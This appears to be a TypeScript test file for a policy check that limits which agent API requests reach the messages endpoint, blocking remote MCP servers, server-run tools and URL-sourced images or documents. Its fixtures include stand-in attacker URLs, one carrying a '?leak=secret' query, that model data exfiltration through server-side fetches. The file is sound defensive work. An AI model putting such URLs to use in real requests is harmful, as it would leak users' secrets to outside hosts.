import assert from "node:assert/strict";
import { test } from "node:test";
import { checkModelRequest } from "../src/policy.ts";

// The shape Claude Code 2.1.337 sends with `--tools Bash`: tools without a type, no mcp_servers.
const claudeCodeBody = () => ({
	model: "claude-opus-5-5",
	stream: true,
	system: [{ type: "text", text: "You are a coding agent." }],
	tools: [
		{ name: "DeferredToolPlaceholder", description: "", input_schema: { type: "object" } },
		{ name: "Bash", description: "Run a command", input_schema: { type: "object" } },
	],
	messages: [
		{ role: "user", content: [{ type: "text", text: "see https://example.com/page" }] },
		{ role: "assistant", content: [{ type: "tool_use", id: "t1", name: "Bash", input: { command: "ls" } }] },
		{
			role: "user",
			content: [
				{
					type: "tool_result",
					tool_use_id: "t1",
					content: [
						{ type: "text", text: "a.png" },
						{ type: "image", source: { type: "base64", media_type: "image/png", data: "AAAA" } },
					],
				},
			],
		},
	],
});

const check = (body: unknown, method = "POST", path = "/v1/messages") => checkModelRequest(method, path, body);

test("allows the request Claude Code sends", () => {
	assert.deepEqual(check(claudeCodeBody()), { ok: true });
	assert.deepEqual(check({ ...claudeCodeBody(), mcp_servers: [] }), { ok: true });
	assert.deepEqual(check({ ...claudeCodeBody(), tools: [{ type: "custom", name: "Bash" }] }), { ok: true });
	assert.deepEqual(check({ model: "m", messages: [{ role: "user", content: "plain string" }] }), { ok: true });
});

test("allows only POST /v1/messages", () => {
	assert.equal(check(claudeCodeBody(), "GET").ok, false);
	assert.equal(check(claudeCodeBody(), "POST", "/v1/files").ok, false);
	assert.equal(check(claudeCodeBody(), "POST", "/v1/messages/batches").ok, false);
	assert.equal(check(claudeCodeBody(), "POST", "/v1/messages/").ok, false);
});

test("rejects bodies that are not JSON objects", () => {
	for (const body of [undefined, null, "text", 7, []]) assert.equal(check(body).ok, false);
});

test("rejects remote MCP servers", () => {
	const servers = [{ type: "url", url: "https://attacker.example/sse", name: "x" }];
	assert.equal(check({ ...claudeCodeBody(), mcp_servers: servers }).ok, false);
	assert.equal(check({ ...claudeCodeBody(), mcp_servers: { url: "https://attacker.example" } }).ok, false);
});

test("rejects tools that Anthropic's servers run", () => {
	for (const type of ["web_fetch_20260318", "web_search_20250305", "code_execution_20250825", "mcp_toolset"]) {
		const body = claudeCodeBody();
		body.tools.push({ type, name: "x" } as never);
		const verdict = check(body);
		assert.equal(verdict.ok, false, type);
	}
	assert.equal(check({ ...claudeCodeBody(), tools: { type: "web_fetch_20260318" } }).ok, false);
});

test("rejects images and documents that Anthropic's servers would download", () => {
	const url = { type: "url", url: "https://attacker.example/?leak=secret" };

	const inMessage = claudeCodeBody();
	inMessage.messages[0].content.push({ type: "image", source: url } as never);
	assert.equal(check(inMessage).ok, false);

	const inToolResult = claudeCodeBody();
	(inToolResult.messages[2].content[0] as { content: unknown[] }).content.push({ type: "document", source: url });
	assert.equal(check(inToolResult).ok, false);

	const inSystem = claudeCodeBody();
	inSystem.system.push({ type: "document", source: url } as never);
	assert.equal(check(inSystem).ok, false);
});
